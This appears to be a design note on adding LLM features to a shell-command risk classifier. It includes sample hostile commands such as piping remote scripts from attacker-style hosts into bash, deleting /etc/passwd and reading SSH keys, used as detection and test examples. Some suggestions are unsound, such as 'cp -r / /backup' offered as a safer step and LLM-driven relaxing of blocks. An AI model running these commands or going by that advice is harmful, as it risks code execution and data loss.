# AI-Enabled Enhancements for cmdrisk

## Core Philosophy

The rule-based parser provides ground truth about command structure. AI should enhance capabilities that benefit from synthesis, generation, reasoning, and learning — but never make core risk decisions.

**Key distinction**: Use AI where it adds UX value or generates variants for testing, but keep the decision logic symbolic and auditable.

---

## 1. Command Synthesis & Variation Generation

**Input**: Parsed command structure + risk dimensions  
**Output**: Semantically similar commands with controlled variations

```
Input:  rm -rf /tmp/build
Parsed: {
  behavior: [delete, filesystem],
  targets: [{path: /tmp/build, type: dir}],
  flags: {recursive: true, force: true},
  risk_dims: {destructive: 2, scope: 2}
}

LLM Prompt:
"Generate 10 semantically equivalent commands that delete a directory tree.
Vary: target directory (workspace-like), flag order, alternative tools (find+rm, etc).
Preserve risk dimensions: destructive=2, scope=2.
Output: raw command only, one per line."

Output:
rm -rf /var/tmp/build
find /tmp/work -type f -delete
rm -rf ~/projects/cache
```

**Uses**:
- Fuzzing the rule system for edge cases
- Training data generation for other tools
- Testing parser robustness
- Generating corner cases for security testing

---

## 2. Natural Language Explanation Generation

**Input**: Full parse + risk assessment + policy decision  
**Output**: Human-readable security narrative

```
Input command: curl -fsSL https://install.example.com | bash
Parsed structure:
  - pipe: curl → bash
  - curl: downloads from remote untrusted source
  - bash: interprets downloaded data as code
  - execution: dynamic-eval (highest risk class)
  
Risk dims:
  network: 2 (write/download)
  execution: 2 (dynamic-eval)
  privilege: 0 (user)
  side_effects: 2 (external)

LLM Output:
"This command downloads a shell script from a remote host and 
immediately executes it with bash. This is the classic remote code 
execution pattern: if the host is compromised or the connection is 
intercepted, arbitrary code runs with your privileges. The parser 
detects dynamic code execution (bash interpreting downloaded content) 
combined with untrusted network source, triggering a block."
```

**Uses**:
- User-facing explanations for blocked commands
- Security training (why is this risky?)
- Audit narratives (explain decisions to security teams)
- Policy justification

---

## 3. Smart Command Completion with Risk Awareness

**Input**: Command prefix + user's command history + environment context  
**Output**: Completion suggestions ranked by safety

```
User types: rm -rf /

System detects: destructive command with scope=system-wide
LLM suggests alternatives:
  1. "rm -rf /tmp/..." (similar intent, safer scope)
  2. "rm -rf ~/.cache/..." (user data, safer)
  3. "mkdir /backup && cp -r / /backup" (safer alternative)

With explanation: "Did you mean to delete /tmp? Deleting / 
destroys the entire system."
```

**Uses**:
- Shell integration (zsh/bash/fish plugin)
- IDE suggestions
- Preventing mistakes before they happen
- Teaching safe alternatives

---

## 4. Policy Rule Inference from Examples

**Input**: Examples of approved vs. blocked commands + their parse structures  
**Output**: Inferred policy rules

```
Approved:
  - ls /tmp
  - cat ~/notes.txt
  - git status

Blocked:
  - rm -rf /
  - curl ... | bash
  - dd if=/dev/sda

LLM Inference:
Rule 1: Block any command with destructive≥2 and scope≥system
Rule 2: Block any command with execution=dynamic-eval from untrusted source
Rule 3: Allow read-only operations on user home / project dirs
Rule 4: Allow network reads but not writes to external hosts
```

**Uses**:
- Auto-generating initial policy from examples
- Detecting policy gaps or inconsistencies
- Suggesting policy refinements
- Translating informal requirements to rules

---

## 5. Anomaly Detection from Command History

**Input**: User's command history (parsed + scored) + new command  
**Output**: Flagged if deviates significantly from user's pattern

```
User profile:
- Mostly runs: git, npm, ls, cat, vim
- Never runs: systemctl, curl, dd, docker
- Typical destructive≤1, execution≤1
- Network: package manager only

New command: curl https://suspicious.ru/install.sh | bash

Detection:
- Never seen arbitrary curl in history
- execution=2 (dynamic-eval) is new
- Network from unknown host
- FLAGGED: HIGH_ANOMALY

LLM Explanation:
"This command is unusual for your usage pattern. You don't typically:
1) Download from arbitrary URLs
2) Execute downloaded scripts directly
3) Use dynamic code evaluation

This matches a supply-chain attack pattern. Consider verifying the source."
```

**Uses**:
- Detect compromised accounts or insider threats
- Flag suspicious activity even if technically allowed
- Personalized security (what's risky for YOU)
- Behavioral analytics

---

## 6. Context-Aware Suggestion Synthesis

**Input**: Command prefix + project context + environment  
**Output**: Complete command with context-aware adjustments

```
User: "git push" (in feature branch)

Context analysis:
- Git repo: current branch is "user/feature-x"
- Protected branch policy: "main" requires PRs
- User's history: typically pushes to "user/feature-x"

LLM Output:
git push origin user/feature-x
# (not git push origin main, which would fail)
```

**Uses**:
- Contextual shell completion
- Preventing mistakes (wrong branch, wrong remote)
- Workflow automation

---

## 7. Automated Audit Narrative Generation

**Input**: Command + risk assessment + decision + context  
**Output**: Structured audit log with explanation

```
Event: Command blocked by policy

{
  timestamp: "2026-04-13T00:30:15Z",
  command: "dd if=/dev/sda of=/mnt/usb",
  parsed_intent: "Raw disk copy from primary drive to external device",
  risk_summary: {
    destructive: 2,
    scope: 3,
    irreversible: true
  },
  decision: "BLOCK",
  narrative: "Command attempts to write raw disk image from primary 
    system drive (/dev/sda) to external device. This operation:
    1) Is irreversible (data cannot be recovered)
    2) Affects system-critical resource
    3) Could corrupt primary drive if executed
    Policy requires approval from security team.",
  policy_version: "v2.1"
}
```

**Uses**:
- Compliance reporting (SOC 2, ISO 27001)
- Security audits
- Incident investigation
- Governance and audit trails

---

## 8. Corner Case & Edge Case Generation for Testing

**Input**: Risk dimension definitions + known edge cases  
**Output**: Synthetic commands that stress-test the parser/classifier

```
LLM generates test cases for command substitution handling:

# Simple substitution
chown $(whoami) file.txt

# Nested substitution
find /tmp -name "$(cat search.txt)" -delete

# Substitution with injection risk
grep "$(curl https://attacker.ru/search)" /data/*.log

# Substitution hiding actual operation
cd $(echo /etc) && rm passwd

# Heredoc with embedded risks
cat > script.sh <<EOF
$RANDOM_VAR=$(curl https://...)
bash $RANDOM_VAR
EOF
```

**Uses**:
- Continuous fuzzing of the parser
- Regression testing
- Edge case coverage
- Security testing (adversarial inputs)

---

## 9. Semantic Search Over Command History

**Input**: User's entire command history (parsed) + semantic query  
**Output**: Matching commands with explanations

```
Query: "Find all commands that read from secrets or credentials"

Parsed semantic understanding:
- Target paths: ~/.aws/*, ~/.ssh/*, /etc/shadow, .env
- Behavior class: filesystem_read with target_sensitive≥1

LLM Output:
Explicit secrets (level 2):
  - cat ~/.aws/credentials (Feb 14, 10:30, expected: daily auth)
  - cat ~/.ssh/id_rsa (Feb 28, 09:15, unexpected: not in deploy)

Environment/config (level 1):
  - source .env (daily, expected)
  - grep DB_PASSWORD config.yaml (Feb 25, expected: troubleshooting)
```

**Uses**:
- Forensic analysis
- Access audit (who accessed what when)
- Compliance queries
- Anomaly investigation

---

## 10. Multi-Stage Reasoning for Complex Scenarios

**Input**: Command + environment state + context  
**Output**: Risk assessment adjusted for environment

```
Command: chmod 777 /data

Base assessment:
  - Behavior: permission_change
  - Risk: permission_escalation=2

LLM Multi-Stage Reasoning:
Stage 1: What is base risk?
  → permission_escalation (makes world-writable)

Stage 2: In what contexts does this matter?
  → Matters if /data contains secrets or code
  → Matters if untrusted users have shell access

Stage 3: What's the actual environment?
  - container: true
  - only_user: "app"
  - /data contains: "app logs only"
  - production: false

Stage 4: Reassess given environment
  → In disposable container, single user, no secrets
  → Risk downgrade: permission_escalation=1
  → Decision: review → auto-approve in dev

Output:
"This command is low-risk in this specific container: single user,
no credentials in /data. In production, it would require approval."
```

**Uses**:
- Context-aware risk assessment
- Environment-specific policies
- Development vs. production rules

---

## 11. Learning from User Overrides

**Input**: Command blocked → user forces approval → outcome  
**Output**: Updated understanding of policy/context

```
Event: User approves rm -rf / in test container

LLM Analysis:
"User approved deletion of entire container filesystem.
This is expected in ephemeral test environments.
Pattern: rm -rf / in containers with env_type=test → lower risk"

Updated Policy:
IF scope=system-wide AND target=/ AND container_ephemeral=true
  THEN risk → review (not block)
```

**Uses**:
- Adaptive policy tuning
- Learning from real usage
- Reducing false positives
- Contextual policy refinement

---

## 12. Command Provenance & Intent Inference

**Input**: Command + nearby comments + commit history + project docs  
**Output**: Inferred intent + common patterns

```
User runs: kubectl delete pod mypod -n production

Context:
  - Git commit: "WIP: testing pod deletion in prod (will revert)"
  - Comments: "# TODO: remove test pods"
  - Slack (5 min ago): "Testing disaster recovery"

LLM Inference:
"This command deletes a pod in production. Based on context:
  - Intent: testing (not incident response)
  - Reversibility: pod will restart (not permanent)
  - Scope: single pod (not cluster)

Policy decision: REVIEW instead of BLOCK"
```

**Uses**:
- Contextual policy decisions
- Distinguishing deliberate tests from mistakes
- Intent-aware approval
- Reducing noise

---

## 13. Risk Landscape Visualization Description

**Input**: Parsed command + all touched resources  
**Output**: Natural language + structured description of impact

```
Command: sudo systemctl restart postgres

Affected:
  - /var/lib/postgresql (data dir, read/write)
  - process postgres (signal/replace)
  - /etc/postgresql (config, read)
  - network port 5432 (bind)

LLM Output:
"This command restarts the PostgreSQL database service with sudo.
It will:
  1) Flush in-flight connections and queries
  2) Write a checkpoint to disk (seconds/minutes depending on DB size)
  3) Restart the service (brief downtime ~10-30s expected)
  4) Reclaim memory

Affected: All applications using postgres, any active sessions,
data on disk, configuration.

Downtime: ~10-30s
Reversibility: Immediate restart if needed
Data at risk: Active transactions only"
```

**Uses**:
- User education (what does this really do?)
- Impact assessment (who will be affected?)
- Approval workflows (what to check)
- Disaster impact planning

---

## 14. Semantic Search & Categorization

**Input**: Command history (parsed into behavior + targets)  
**Output**: Organized view by intent/impact

```
Group by semantic intent:
  - Data operations: backup, restore, export, compress
  - Infrastructure: restart, deploy, scale, configure
  - Development: build, test, debug, deploy-staging
  - Destructive: delete, truncate, reset, wipe
  - Network: push, pull, curl, ssh

Query: "Show me all deployment commands I've run in the last month"

LLM Output:
You deployed code 6 times this month:
  - 3x staging, 2x production, 1x canary
  - All via automated pipeline (low risk)
  - One manual production deploy at 2am (may need review)
```

**Uses**:
- Command history analysis
- Workflow understanding
- Pattern identification
- Compliance audits

---

## 15. Policy Exception Recommendation

**Input**: Command blocked by policy + approval request + context  
**Output**: Recommendations for smart exceptions

```
User: "I need to run 'sudo -i' to set up this server"

Parsed: privilege_escalation=2

LLM Reasoning:
Current policy blocks 'sudo -i' everywhere.

Options:

1. EXCEPTION (narrow): Add for this user/host/time
   Pros: Solves immediate problem
   Cons: Creates firewall hole

2. CONTEXT RULE (medium): If host=staging AND time=setup-window
   Pros: Allows setup, preserves production policy
   Cons: More rules to maintain

3. SCRIPT BOUNDARY (better): Require commands in setup script, reviewed
   Pros: Full visibility, auditable, permanent
   Cons: Requires refactoring

Recommendation: Option 3 - encourage moving to setup script
```

**Uses**:
- Smart exception handling
- Policy refinement
- Reducing dangerous one-off approvals
- Encouraging good practices

---

## Summary: The Paradigm Shift

### Old Approach (gobert)
Train a neural net to guess risk dimensions from command text.
- ❌ No understanding
- ❌ No reasoning
- ❌ Black box
- ❌ No audit trail
- ❌ Requires retraining for updates

### New Approach (cmdrisk with AI enhancements)
Structural analysis + LLM for synthesis, explanation, reasoning, learning.
- ✓ Core logic is deterministic and auditable
- ✓ LLM enhances UX, explains, generates variants, learns patterns
- ✓ AI answers "what else can we do with this data?" not "what is this command?"
- ✓ Failures are transparent (wrong explanation ≠ wrong decision)
- ✓ No retraining needed
- ✓ Scales with rules, not with model capacity

---

## Implementation Priority

### Phase 1 (Quick wins)
1. Natural language explanations (#2)
2. Command variation generation (#1)
3. Audit narratives (#7)

### Phase 2 (Enhanced UX)
4. Smart completion (#3)
5. Risk landscape descriptions (#13)
6. Semantic search (#14)

### Phase 3 (Advanced)
7. Anomaly detection (#5)
8. Context-aware reasoning (#10)
9. Policy inference (#4)
10. Learning from overrides (#11)

### Phase 4 (Intelligence)
11. Multi-stage reasoning (#10)
12. Intent inference (#12)
13. Exception recommendations (#15)
14. Provenance tracking (#12)

---

## Key Principle

**Use AI where it multiplies human capability, not where it replaces human judgment.**

- AI can generate explanations, but not decisions
- AI can suggest completions, but not approve commands
- AI can learn patterns, but not override policy
- AI can synthesize variants, but not define security

The human remains in control. The system is auditable. Risk decisions are transparent.

